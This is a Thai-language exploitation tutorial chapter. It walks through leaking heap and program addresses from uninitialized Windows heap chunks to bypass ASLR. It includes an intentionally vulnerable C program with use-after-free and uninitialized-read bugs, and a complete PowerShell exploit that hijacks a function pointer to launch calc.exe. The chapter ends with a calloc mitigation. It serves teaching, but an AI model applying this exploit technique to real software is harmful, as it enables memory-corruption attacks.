---
title: Heap Leak
order: 35
draft: true
description: malloc ไม่ได้ล้าง memory ให้เรา ของเก่าที่ค้างอยู่ใน chunk เลยกลายเป็น address ให้เรา leak
cover: /images/pwnbook/windows/heap-based/heap-leak/cover.png
downloads:
  - name: win-heap-leak.zip
    url: /downloads/pwnbook/windows/win-heap-leak.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

ในบท [Use After Free](/pwnbook/windows/heap-based/use-after-free/) เราเขียน address ของ `win` ลงไปตรง ๆ ได้เลย เพราะผมปิด `ASLR` ไว้ให้

แต่ถ้า `ASLR` เปิดอยู่ล่ะ ? เราก็ต้อง **leak address** ออกมาให้ได้ก่อนเหมือนฝั่ง Stack

ข่าวดีคือ Heap เป็นที่ที่ leak ง่ายมากครับ เพราะนิสัยข้อนึงของ `malloc`

> [!IMPORTANT] `malloc` ไม่ได้ล้าง memory
> `malloc` คืน chunk มาให้เรา **ทั้งอย่างนั้นเลย** ข้างในจะมีอะไรค้างอยู่ก็ช่าง (คนที่ล้างให้คือ `calloc`) \
> เพราะฉะนั้นแล้วถ้า chunk นั้นเคยเป็นของคนอื่นมาก่อน ข้อมูลของเจ้าของเก่าก็ยังอยู่ครบ และ ถ้าโปรแกรม print มันออกมาก่อนจะเขียนทับ เราก็ได้เห็นหมด

ช่องโหว่แบบนี้เรียกว่า **`Uninitialized Memory`** ครับ

----
# โจทย์

```c {7-11,41,46,47,51,52}
// leak.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

typedef struct {
    char name[16];                      // +0x00
    void (*speak)(void);                // +0x10
    char bio[0x1e8];                    // +0x18
} Pet;                                  // 0x200 bytes

Pet  *pet  = NULL;
unsigned long long *note = NULL;

void meow(void) { printf("%s: meow~\n", pet->name); }

void win(void) {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

int main(int argc, char **argv) {
    int c, len, i;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !freopen(argv[1], "rb", stdin)) {
        puts("usage: leak.exe <file>");
        return 1;
    }

    while ((c = getchar()) != EOF) {
        switch (c) {
        case 'n':                                   // new pet
            pet = malloc(sizeof(Pet));
            strcpy(pet->name, "mochi");
            pet->speak = meow;
            puts("[n] new pet");
            break;
        case 'f':                                   // free pet
            free(pet);                              // [1] ไม่ได้ pet = NULL (UAF เหมือนเดิม)
            puts("[f] bye pet");
            break;
        case 'w':                                   // write note <len> <data>
            len = getchar();
            note = malloc(0x200);                   // [2] malloc ไม่ได้ล้าง memory ให้
            fread(note, 1, len, stdin);             //     เขียนแค่ len bytes
            printf("[w] note (%d bytes)\n", len);
            break;
        case 'r':                                   // read note
            for (i = 0; i < 4; i++)                 // [3] แต่ print ออกมา 32 bytes เสมอ
                printf("[r] +0x%02x: %016llx\n", i * 8, note[i]);
            break;
        case 's':                                   // speak
            pet->speak();
            break;
        }
    }
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi leak.c /Fe:leak.exe /link /DEBUG
```

**`ASLR` เปิดอยู่** นะครับ ไม่มี `/DYNAMICBASE:NO`

โจทย์คือ `UAF` ตัวเดิมจากบทก่อนเลย (`[1]` ยังไม่ได้ตั้ง `pet = NULL` เหมือนเดิม) แต่มีของเพิ่มมา 2 อย่าง

| คำสั่ง | ทำอะไร |
|:---|:---|
| `n` | สร้าง `Pet` (`malloc(0x200)`) |
| `f` | `free(pet)` |
| `w <len> <data>` | สร้าง note (`malloc(0x200)`) แล้วเขียนข้อมูลลงไป **แค่ `len` bytes** |
| `r` | อ่าน note ออกมา **32 bytes เสมอ** |
| `s` | `pet->speak()` |

เห็นปัญหาไหมครับ ? `[2]` เขียนแค่ `len` bytes แต่ `[3]` อ่านออกมา 32 bytes เสมอ ถ้าเราเขียนไป 0 bytes แล้วสั่งอ่าน สิ่งที่ออกมาก็คือ **ของที่ค้างอยู่ใน chunk นั้น** ทั้งหมด

แล้วสังเกตด้วยครับว่ารอบนี้ `speak` ย้ายไปอยู่ที่ `+0x10` แล้ว ไม่ได้อยู่ตัวแรกเหมือนบทก่อน เดี๋ยวจะรู้ว่าทำไม

# ของที่ค้างอยู่ใน chunk

ลองเลยครับ `n`, `f`, `w` (0 bytes), `r`

```text
[n] new pet
[f] bye pet
[w] note (0 bytes)
[r] +0x00: 000001f722b8e2d0
[r] +0x08: 000001f722b80150
[r] +0x10: 00007ff7900a1000
[r] +0x18: 00690062002e0031
```

เราไม่ได้เขียนอะไรลงไปใน note เลยสัก byte แต่มีของออกมาเพียบ และ มันมาจาก 2 แหล่งครับ

```memory
id: leak-chunk
title: chunk เดียวกัน ก่อน free และ หลัง free
caption: ตอนยังเป็น `Pet` ช่อง `+0x10` เก็บ function pointer `speak` ที่ชี้ไป `meow`
[chunk]
+0x00 | name: "mochi"
+0x08 | name (ต่อ)
+0x10 | speak ชี้ไป meow | function pointer #gold
+0x18 | bio (ยังไม่เคยเขียน) | ขยะจากเจ้าของคนก่อนหน้า Pet
--- `free(pet)` Heap เอา 16 bytes แรกไปเก็บ `Flink` กับ `Blink` แต่ส่วนที่เหลือไม่ได้ล้าง
+0x00 = Flink: address ใน Heap #blue
+0x08 = Blink: address ใน Heap #blue
+0x10 | ยังค้างอยู่ #red
--- `note` ได้ chunk นี้ไปต่อ แล้วโปรแกรมพิมพ์มันออกมาทั้งที่ยังไม่ได้เขียนอะไรลงไป เราเลยได้ทั้ง address ใน Heap และ address ของ `meow`
+0x00 .. +0x10 #green
```

## Flink / Blink: address ของ Heap

พอ chunk ถูก `free` `Back-End` จะเอามันไปต่อใน `Free List` ซึ่งเป็น linked list ครับ และ pointer ของ list (`Flink` กับ `Blink`) ก็ถูกเขียนไว้ **ใน 16 bytes แรกของ chunk ที่ว่างนั่นเอง** ทับ `name` ของเราไปเลย

เพราะฉะนั้นแล้ว `+0x00` กับ `+0x08` เลยเป็น address ที่ชี้ไปที่ไหนสักแห่งใน Heap (chunk ว่างตัวอื่น หรือ หัวของ list ที่อยู่ใน `_HEAP`)

> [!NOTE]
> นี่คือเหตุผลที่ผมย้าย `speak` ไปไว้ที่ `+0x10` ครับ ถ้ามันอยู่ที่ `+0x00` เหมือนบทก่อน มันจะโดน `Flink` เขียนทับไปตั้งแต่ตอน `free` แล้วเราจะไม่ได้เห็น \
> ฝั่ง Linux ก็เหมือนกันเลยครับ `fd` / `bk` ของ `unsorted bin` คือท่า leak `libc` ยอดฮิต ต่างกันแค่บน Windows มันชี้เข้าไปใน Heap เอง ไม่ได้ชี้ไปที่ `DLL`

## speak: address ของโปรแกรม

ส่วน `+0x10` คือ `00007ff7900a1000` หน้าตาแบบนี้ไม่ใช่ Heap แล้วครับ มันคือ `pet->speak` ที่ **ค้างมาจากตอนที่ chunk นี้ยังเป็น `Pet`** หรือ address ของ `meow` นั่นเอง

![windbg](/images/pwnbook/windows/heap-based/heap-leak/leak-windbg.png "note ที่ยังไม่ได้เขียนอะไรเลย")

- `+0x00` = `00000227b8ba0150` ส่วน `ProcessHeap` (`@$peb+30`) = `00000227b8ba0000` อยู่ใน Heap เดียวกันจริง ๆ
- `+0x10` = `leak!meow` `WinDbg` บอกชื่อให้เลย

```text title="WinDbg"
0:000> ? leak!meow - leak
Evaluate expression: 4096 = 00000000`00001000
0:000> ? leak!win - leak
Evaluate expression: 4144 = 00000000`00001030
```

```text
base = leak - 0x1000
win  = base + 0x1030
```

# Exploit

ได้ address ของ `win` แล้ว ที่เหลือก็คือ `UAF` แบบเดิมเลยครับ `n`, `f` แล้ว `w` ทับ `speak` ด้วย `win` (รอบนี้ต้องถม `name` 16 bytes ก่อน เพราะ `speak` อยู่ที่ `+0x10`)

```powershell title="exploit.ps1"
function p64([Int64]$v) { [BitConverter]::GetBytes($v) }
function ascii($s) { [Text.Encoding]::ASCII.GetBytes($s) }

# [1] รอบแรก: สร้าง pet, free, ขอ note มาทับที่เดิมโดยไม่เขียนอะไรเลย แล้วอ่านออกมา
[byte[]]$cmds = @()
$cmds += ascii "nf"
$cmds += ascii "w"
$cmds += [byte]0                                # len = 0
$cmds += ascii "r"
[IO.File]::WriteAllBytes("C:\pwn\leak_1.bin", [byte[]]$cmds)

$out  = & C:\pwn\leak.exe C:\pwn\leak_1.bin
$out
$heap = [Convert]::ToInt64(($out | sls "\+0x00").Line.Split(":")[1].Trim(), 16)
$meow = [Convert]::ToInt64(($out | sls "\+0x10").Line.Split(":")[1].Trim(), 16)
$base = $meow - 0x1000
$win  = $base + 0x1030
"heap pointer = 0x{0:x}" -f $heap
"base         = 0x{0:x}" -f $base
"win          = 0x{0:x}" -f $win

# [2] รอบสอง: UAF เหมือนเดิม แต่ใช้ address ของ win ที่เพิ่ง leak มา
[byte[]]$cmds = @()
$cmds += ascii "nf"
$cmds += ascii "w"
$cmds += [byte]0x18                             # len = 0x18
$cmds += [byte[]](,0x41 * 16)                   # name
$cmds += p64 $win                               # speak = win
$cmds += ascii "s"
[IO.File]::WriteAllBytes("C:\pwn\leak_2.bin", [byte[]]$cmds)
C:\pwn\leak.exe C:\pwn\leak_2.bin
```

```payload title="ไฟล์ leak_2.bin (รอบสอง)"
"n" | สร้าง pet
"f" | free pet #red
"w" | เขียน note #gold
p8(0x18) | len
"A" * 16 | ทับ `name` #dim
p64(win) | ทับ `speak` #red
"s" | `pet->speak()` #green
```

![calc](/images/pwnbook/windows/heap-based/heap-leak/leak-calc.png "leak ในรอบแรก แล้ว UAF ในรอบสอง")

`you win!` ครับ ^^ `ASLR` เปิดอยู่ก็ไม่ช่วยอะไร เพราะ address ที่เราต้องการค้างอยู่ใน Heap ให้หยิบเอง

# หาของ leak จากไหนได้บ้าง

| แหล่ง | ได้ address ของอะไร |
|:---|:---|
| `Flink` / `Blink` ของ chunk ที่ถูก `free` | Heap |
| function pointer หรือ `vtable` ของ object เก่า | `.exe` หรือ `DLL` ที่ object นั้นมาจาก |
| pointer ไป object อื่น ที่ค้างอยู่ใน struct | Heap |
| buffer ที่เคยเก็บ address ของตัวแปร local | Stack |

> [!TIP]
> ช่องโหว่ leak ไม่ได้มาจาก `Uninitialized Memory` อย่างเดียวนะครับ ช่องโหว่อื่นที่เราเรียนไปก็ leak ได้เหมือนกัน เช่น อ่านเลย buffer (`%s` ที่ไม่มี null ในบท `ASLR Bypass`), `Type Confusion` ที่อ่าน pointer เป็นตัวเลข หรือ `UAF` ที่อ่าน object ใหม่ผ่าน pointer เก่า

# วิธีป้องกัน

```c
note = calloc(1, 0x200);        // ล้างเป็น 0 ให้ก่อนเสมอ
```

หรือ อ่านออกมาเท่าที่เขียนลงไปจริง ๆ เท่านั้นครับ

ไฟล์ทั้งหมดอยู่ใน `win-heap-leak.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
